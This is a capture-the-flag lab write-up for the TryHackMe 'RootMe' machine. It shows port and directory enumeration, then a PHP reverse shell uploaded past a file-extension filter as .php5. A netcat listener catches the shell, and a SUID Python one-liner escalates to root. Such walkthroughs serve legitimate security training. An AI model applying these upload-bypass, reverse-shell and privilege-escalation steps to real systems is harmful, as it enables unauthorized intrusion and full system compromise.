RootMe](https://tryhackme.com/room/rrootme)

Box-IP = 10.10.9.84

Starting with basic enumeration
nmap -sC -sV -Pn -oN nmap_initial 10.10.9.84
-sC = Common Scripts
-sV = Versioning
-Pn = do not ping
-oN = output results to file

Nmap scan report for 10.10.9.84
Host is up (0.12s latency).
Not shown: 998 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 4a:b9:16:08:84:c2:54:48:ba:5c:fd:3f:22:5f:22:14 (RSA)
|   256 a9:a6:86:e8:ec:96:c3:f0:03:cd:16:d5:49:73:d0:82 (ECDSA)
|_  256 22:f6:b5:a6:54:d9:78:7c:26:03:5a:95:f3:f9:df:cd (ED25519)
80/tcp open  http    Apache httpd 2.4.29 ((Ubuntu))
|_http-title: HackIT - Home
| http-cookie-flags: 
|   /: 
|     PHPSESSID: 
|_      httponly flag not set
|_http-server-header: Apache/2.4.29 (Ubuntu)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 12.85 seconds

Following our initial Scan I will being running two additonal to make sure we do not miss anything
nmap -p- -Pn -T4 -oN nmap_allPorts 10.10.9.84  
-- Scans all ports

nikto -h 10.10.9.84
-- This will enumerate the website for common vulnerabilities

We will start by viewing the website to see what we can find:
1. Nothing Interesting in the source page or the css files
2. Running a gobuster scan
gobuster dir -u http://10.10.9.84/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -t 64 -x txt,php
-u = url
-w = wordlist
-t = threads to be used
-x = extensions to try

/uploads              (Status: 301) [Size: 310] [--> http://10.10.9.84/uploads/]
/index.php            (Status: 200) [Size: 616]                                 
/css                  (Status: 301) [Size: 306] [--> http://10.10.9.84/css/]    
/js                   (Status: 301) [Size: 305] [--> http://10.10.9.84/js/]     
/panel                (Status: 301) [Size: 308] [--> http://10.10.9.84/panel/]  

Navigating to the /panel endpoint we see an upload page.

![image](https://user-images.githubusercontent.com/95198819/186203290-b17b65ed-a5af-4515-9cbb-1b0362a08e42.png)

We will try and upload a shell from revshells.com for .php

![image](https://user-images.githubusercontent.com/95198819/186203634-3dd8e2b5-8db7-4480-a3af-57e3b2717c46.png)


Alright so PHP is not permitted, but I wonder what the filtering here looks like. I will be trying to do an upload of exploit.php5

![image](https://user-images.githubusercontent.com/95198819/186203858-834e1aca-0eaa-44f7-be59-aff392d18f11.png)

Bingo!

We will now navigate to /uploads endpoint and we see our file presented there.
Before we click, lets start a listener on our attacking machine

└─# nc -lnvp 9001                                  
listening on [any] 9001 ...
connect to [10.9.2.110] from (UNKNOWN) [10.10.9.84] 55664
Linux rootme 4.15.0-112-generic #113-Ubuntu SMP Thu Jul 9 23:41:39 UTC 2020 x86_64 x86_64 x86_64 GNU/Linux
 15:52:10 up 14 min,  0 users,  load average: 0.21, 0.57, 0.49
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
uid=33(www-data) gid=33(www-data) groups=33(www-data)
sh: 0: can't access tty; job control turned off
$ 

Nice lets stabilize the shell and check who we are
bash-4.4$ whoami
www-data

When we read /etc/passwd we see that we have another user rootme

When we run the following command:
find / -type f -perm -4000 2>/dev/null
we find an interesting binary with a SUID set /usr/bin/python

Referencing GTFO bins we can find a route for privilege escalation:

./python -c 'import os; os.execl("/bin/sh", "sh", "-p")'

Running the command we see:
bash-4.4$ python -c 'import os;os.execl("/bin/sh", "sh", "-p")'
# whoami
root
# 

We have acheived root!











